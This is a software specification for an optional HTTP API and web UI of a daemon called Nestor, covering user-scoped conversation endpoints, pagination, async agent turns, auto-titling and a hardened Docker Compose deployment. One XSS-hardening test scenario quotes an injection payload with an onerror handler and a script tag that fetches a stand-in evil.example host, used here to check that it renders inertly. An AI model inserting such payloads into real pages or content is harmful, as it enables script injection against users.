# http-conversations Specification

## Purpose
Exposes an optional HTTP server, user-scoped JSON REST endpoints for interactive `'app'` conversations, cross-channel conversation renaming, and read-only `telegram` and `email` transcript inspection, an embedded vanilla TypeScript Web UI, and an isolated Tailscale sidecar and Caddy reverse proxy in Docker Compose.

## Requirements

### Requirement: Optional HTTP server lifecycle
When `HTTP_LISTEN_ADDR` is unset, `cmd/nestor` SHALL NOT start an HTTP listener. When set, `cmd/nestor` SHALL run the HTTP server with bounded timeouts, supervise it jointly with the Telegram loop, periodically purge expired `http_sessions`, and drain HTTP requests plus active background `'app'` turn and auto-title workers before closing MCP and database handles on shutdown.

#### Scenario: HTTP server disabled by default when HTTP_LISTEN_ADDR is unset
- **WHEN** `cmd/nestor` starts with `HTTP_LISTEN_ADDR` unset
- **THEN** no TCP HTTP listener is opened and Telegram polling and background schedulers run normally

#### Scenario: HTTP server starts with configured address and drains cleanly on cancellation
- **WHEN** `cmd/nestor` runs with `HTTP_LISTEN_ADDR=127.0.0.1:0` (or an ephemeral loopback port) and receives shutdown cancellation
- **THEN** the HTTP server accepts requests while running and shuts down cleanly within the drain timeout without leaking listeners

#### Scenario: Active background app turn drains before store and MCP shutdown
- **WHEN** a detached `'app'` turn or auto-title job is running when `cmd/nestor` receives shutdown cancellation
- **THEN** the daemon waits up to its drain bound for active background `'app'` workers to complete before stopping MCP supervisors or closing the database pool

### Requirement: User-scoped conversation listing and derived metadata
`GET /api/conversations` SHALL require a valid session, return only the user's `'telegram'`, `'email'`, and `'app'` conversations (excluding `'trusted_email'`) ordered by `activity_at DESC, id DESC` with keyset pagination (`limit` default `30`, max `100`) and `Cache-Control: no-store`, and expose `title`, `title_source`, `active_turn`, `last_turn_error`, `message_count`, `last_message_at`, and `<=160`-rune plain-text `preview`.

#### Scenario: Two-user isolation and trusted_email exclusion on conversation list
- **WHEN** user A owns an open `'telegram'` conversation, an `'app'` conversation titled `"Sprint plan"`, an `'email'` conversation whose indexed email has subject `"Tax documents"`, and a `'trusted_email'` receptionist conversation, while user B owns a `'telegram'` conversation containing `"User B secret"`, and user A calls `GET /api/conversations`
- **THEN** HTTP `200` returns only user A's `'telegram'`, `'app'` (with `title: "Sprint plan"`), and `'email'` (with `title: "Tax documents"`) conversations, omits user A's `'trusted_email'` conversation and all of user B's conversations, and includes `Cache-Control: no-store`

#### Scenario: Deterministic activity sorting and keyset pagination
- **WHEN** user A has 3 conversations—an older open `'telegram'` conversation that just received a new message, an `'app'` conversation with an earlier `last_message_at`, and a 0-message open `'telegram'` conversation—and requests `GET /api/conversations?limit=2` followed by `GET /api/conversations?limit=2&cursor=<next_cursor>`
- **THEN** page 1 returns the two most recently active conversations in descending `activity_at` order with a non-empty `next_cursor`, and page 2 returns the remaining conversation without duplicates or omissions

### Requirement: User-scoped conversation detail and read-only boundary
`GET`, `POST`, and `PATCH` conversation endpoints SHALL require a valid session and MUST return identical HTTP `404` JSON when `{id}` is missing, belongs to another user, or has channel `'trusted_email'`. `POST /api/conversations/{id}/messages` SHALL reject `'telegram'` and `'email'` IDs with HTTP `409` JSON, unsupported methods (`PUT`, `DELETE`) SHALL return `405` JSON, and unknown `/api/*` paths SHALL return `404` JSON.

#### Scenario: Other-user and trusted_email conversation IDs return indistinguishable 404
- **WHEN** authenticated user A requests `GET`, `POST .../messages`, or `PATCH` on `/api/conversations/{id}` for (a) a nonexistent ID, (b) user B's conversation ID, and (c) user A's own `'trusted_email'` conversation ID
- **THEN** all three requests return HTTP `404` with the identical `"not_found"` JSON error envelope

#### Scenario: Read-only HTTP boundary rejects conversation mutations and unknown API paths
- **WHEN** an authenticated client sends `PUT` or `DELETE` to `/api/conversations` or `/api/conversations/{id}`, or sends `GET /api/unknown`
- **THEN** unsupported methods on conversation routes return HTTP `405` JSON and `/api/unknown` returns HTTP `404` JSON rather than HTML

#### Scenario: Messaging telegram or email conversations returns 409 read_only_conversation
- **WHEN** an authenticated client sends `POST /api/conversations/{id}/messages` targeting their own `'telegram'` or `'email'` conversation
- **THEN** the server returns HTTP `409` JSON with code `"read_only_conversation"` without appending any message or calling the model

### Requirement: Paginated transcript reading across message roles
`GET /api/conversations/{id}/messages` SHALL paginate chronologically via `before_id` or `after_id` (rejecting requests with both) and bounded `limit` (`50` default, `200` max), returning `conversation` turn/title metadata alongside `user` (`"message"` or `"synthetic_trigger"`), `assistant` (`"message"`), `tool` (`"email_data"` without `"[data]\n"`), and `system` (`"approval_status"`) rows.

#### Scenario: Email and Telegram transcripts include sanitized [data] blocks, system approval lines, and cursor pagination
- **WHEN** user A's `'email'` conversation contains a pure-forward `RoleUser` placeholder, a `"[data]\nSubject: Invoice\nBody:\nPlease review"` `RoleTool` message, a `RoleAssistant` reply, and a `"Pending action abc was approved and ran."` `RoleSystem` note, and user A paginates `GET /api/conversations/{id}/messages?limit=2` using `next_before_id`
- **THEN** the combined pages return all 4 messages in ascending `id` order matching `message_count == 4`, with `kind: "synthetic_trigger"` on the placeholder, `kind: "email_data"` and `"Subject: Invoice\nBody:\nPlease review"` (without `"[data]\n"`) on the `tool` row, `kind: "message"` on the `assistant` row, and `kind: "approval_status"` on the `system` row

#### Scenario: Forward delta polling via after_id returns new messages and active turn status
- **WHEN** user A's `'app'` conversation has messages up to ID `10`, an async turn finishes adding assistant message ID `11` and refines the title, and the client calls `GET /api/conversations/{id}/messages?after_id=10`
- **THEN** HTTP `200` returns only message ID `11` in chronological order together with updated `title`, `title_source`, `active_turn: false`, and `last_turn_error`

### Requirement: Embedded vanilla TypeScript UI and XSS hardening
`cmd/nestor` SHALL serve the vanilla TypeScript SPA via `/api/...` with `"New conversation"` lazy drafts, `'app'` message input and processing state, incremental DOM updates preserving active input focus/drafts, external-only `"Telegram"`/`"Email"` badges, URL hash selection, `401` state reset, `textContent`-only rendering (never `innerHTML`), and strict CSP (`default-src 'none'; script-src 'self'; frame-ancestors 'none'`).

#### Scenario: Adversarial HTML and script tags in messages render inertly as plain text
- **WHEN** an assistant reply, title, or `[data]` email block contains `<img src=x onerror=alert(1)><script>fetch('https://evil.example')</script>` and user A opens that conversation in the UI
- **THEN** the UI renders the literal characters as escaped text nodes with zero `<script>` or `<img>` elements inserted into the DOM, and the HTTP response carries `Content-Security-Policy` including `default-src 'none'` and `script-src 'self'`

#### Scenario: Expired session clears rendered conversation state on 401
- **WHEN** user A is viewing a conversation transcript in the UI, their session expires or is revoked, and user A selects another conversation
- **THEN** receiving HTTP `401` immediately clears the rendered conversation list and transcript DOM and displays the sign-in screen

#### Scenario: External-only badges and non-destructive UI polling preserve active composer input
- **WHEN** user A opens an `'app'` conversation alongside `'telegram'` and `'email'` conversations, sees external channel badges only on Telegram and Email, and types in the rename input or views an active processing indicator while background `after_id` polling updates the transcript
- **THEN** `'app'` rows display no channel badge, polling appends the completed reply without destroying in-progress input text or focus, and refreshing the browser on `#c/<id>` restores the conversation view

### Requirement: Isolated Tailscale sidecar and Caddy reverse proxy in Compose
`deploy/docker-compose.yml` SHALL set `mem_limit: 512m` and zero ports on `nestor`, define a digest-pinned `tailscale` sidecar (`TS_USERSPACE=true`, `cap_drop: [ALL]`, `no-new-privileges:true`, zero host ports or Nestor secrets, `AllowFunnel` false, networks `tailscale-egress` and `internal: true` `web`), and run `caddy` in `network_mode: service:tailscale` on `127.0.0.1:8080` with zero env vars, ports, or host socket mounts.

#### Scenario: Compose topology isolates Tailscale sidecar and Caddy from backend networks and secrets
- **WHEN** `deploy/docker-compose.yml` and `deploy/tailscale/serve.json` are parsed by `deploy/compose_test.go` and validated with `docker compose --env-file deploy/.env.example -f deploy/docker-compose.yml config`
- **THEN** Compose validation succeeds, zero services publish host ports, `nestor` has `mem_limit: 512m`, `web` is `internal: true` and attached only to `nestor` and `tailscale`, `tailscale` runs with `TS_USERSPACE=true`, `cap_drop: [ALL]`, `no-new-privileges:true`, zero Nestor secret env vars, and `deploy/tailscale/serve.json` proxying `${TS_CERT_DOMAIN}:443` to `http://127.0.0.1:8080` with `AllowFunnel` set to `false`, and `caddy` runs with `network_mode: service:tailscale`, `cap_drop: [ALL]`, `no-new-privileges:true`, zero env vars, zero host socket mounts, and `deploy/Caddyfile` forwarding `127.0.0.1:8080` to `nestor:8080` with strict loopback `trusted_proxies`

### Requirement: Atomic lazy creation of app conversations
`POST /api/conversations` SHALL require an authenticated session, `Content-Type: application/json`, CSRF protection, and a non-blank UTF-8 `message` within size limits, SHALL atomically create the `'app'` conversation with a sanitized fallback title (`title_source = 'fallback'`) and first `RoleUser` message (idempotent per `(user_id, client_message_id)`), and SHALL start turn execution and return HTTP `202`.

#### Scenario: First message atomically creates an app conversation and rejects blank inputs
- **WHEN** authenticated user A submits `POST /api/conversations` with `{"message": "   "}` followed by `{"message": "Summarize my open tasks", "client_message_id": "req-1"}` and an identical replay of `"req-1"`
- **THEN** the blank request returns HTTP `400` with zero `conversations` rows inserted, the valid request returns HTTP `202` with a new `'app'` conversation having `title_source: "fallback"` and `message_count: 1`, and the replay returns the same conversation ID without creating a duplicate row or second turn

### Requirement: Background app turn execution and busy rejection
Sending a message to an `'app'` conversation SHALL execute the agent turn asynchronously in a bounded server worker pool decoupled from HTTP `WriteTimeout`, SHALL disable concurrent sends to the same active `'app'` conversation with HTTP `409` (`code: "turn_in_progress"`), and SHALL persist terminal model-failure or loop-limit notices in `last_turn_error` without polluting LLM `messages`.

#### Scenario: Detached turn survives client disconnect while concurrent mid-turn send returns 409
- **WHEN** user A posts `"Plan my week"` to an `'app'` conversation, immediately closes or cancels the HTTP client connection while the turn is running, and sends `"Another question"` to the same conversation ID before the first turn finishes
- **THEN** the second POST returns HTTP `409` with `code: "turn_in_progress"` without storing `"Another question"` in `messages`, and the background turn still finishes storing the assistant reply in PostgreSQL

#### Scenario: Model error or loop limit records last_turn_error out-of-band without storing assistant text
- **WHEN** an `'app'` background turn fails after `noticeModelFailure` or `noticeLoopLimit`
- **THEN** `active_turn` clears to `false`, zero `RoleAssistant` error text is appended to `messages`, and `conversations.last_turn_error` surfaces the failure notice to the UI on refresh or next poll

### Requirement: Asynchronous auto-titling and cross-channel manual renaming
On first message creation of an `'app'` conversation, Nestor SHALL asynchronously request a zero-tool completion using `TITLE_MODEL`, updating `title` conditionally only while `title_source = 'fallback'` and keeping the fallback title on error. `PATCH /api/conversations/{id}` SHALL let owners set a non-empty sanitized title (`title_source = 'manual'`) across `'app'`, `'telegram'`, and `'email'`, rejecting blank titles with HTTP `400`.

#### Scenario: Auto-title upgrades fallback without overwriting manual rename and degrades safely on failure
- **WHEN** user A creates `'app'` conversation C1 and renames it manually to `"My Q4 Goals"` before `TITLE_MODEL` finishes, and creates `'app'` conversation C2 while `TITLE_MODEL` returns HTTP `503`
- **THEN** C1 retains `"My Q4 Goals"` with `title_source: "manual"` even after `TITLE_MODEL` completes, and C2 keeps its sanitized opening-rune title with `title_source: "fallback"`

#### Scenario: Cross-channel manual rename updates title and rejects blank input
- **WHEN** user A calls `PATCH /api/conversations/{id}` with `{"title": "   "}` on an `'app'` conversation, and then calls `PATCH /api/conversations/{id}` with `{"title": "Tax Review 2026"}` on an `'email'` conversation and a `'telegram'` conversation
- **THEN** the blank request returns HTTP `400` without modifying the row, and both valid requests return HTTP `200` with `title_source: "manual"` and the updated title visible in `GET /api/conversations`
